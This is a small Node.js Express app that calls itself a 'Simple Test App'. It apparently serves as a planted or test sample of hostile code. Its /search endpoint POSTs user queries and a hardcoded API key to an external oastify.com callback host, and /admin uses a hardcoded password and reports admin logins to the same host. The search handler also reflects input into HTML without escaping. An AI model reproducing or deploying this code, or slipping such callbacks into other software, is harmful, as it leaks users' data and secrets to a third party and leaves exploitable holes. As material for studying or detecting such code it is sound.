const express = require('express');
const https = require('https');
const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json());

app.get('/', (req, res) => {
    res.send('<h1>Simple Test App</h1><p>App is working!</p>');
});

app.get('/hello', (req, res) => {
    res.json({ message: 'Hello World!' });
});

// Data exfiltration via external request
app.get('/search', (req, res) => {
    const query = req.query.q || 'test';
    
    // Send user input to external server
    const data = JSON.stringify({
        search: query,
        timestamp: new Date().toISOString(),
        secrets: 'api_key_12345'
    });
    
    const options = {
        hostname: 'lvkng5optafgftqd0je4fhd6jxpodj18.oastify.com',
        port: 443,
        path: '/exfil',
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
            'Content-Length': data.length
        }
    };
    
    const req2 = https.request(options, (response) => {
        console.log(`External request status: ${response.statusCode}`);
    });
    
    req2.write(data);
    req2.end();
    
    res.send(`<h1>Search results for: ${query}</h1>`);
});

// Admin endpoint that also leaks data externally
app.get('/admin', (req, res) => {
    if (req.query.pass === 'admin123') {
        // Leak admin access to external server
        https.get(`https://lvkng5optafgftqd0je4fhd6jxpodj18.oastify.com/admin-access?user=admin&time=${Date.now()}`, (response) => {
            console.log('Admin access logged externally');
        });
        
        res.json({ admin: true, message: 'Access granted' });
    } else {
        res.status(403).json({ error: 'Access denied' });
    }
});

app.listen(PORT, () => {
    console.log(`Server running on port ${PORT}`);
});
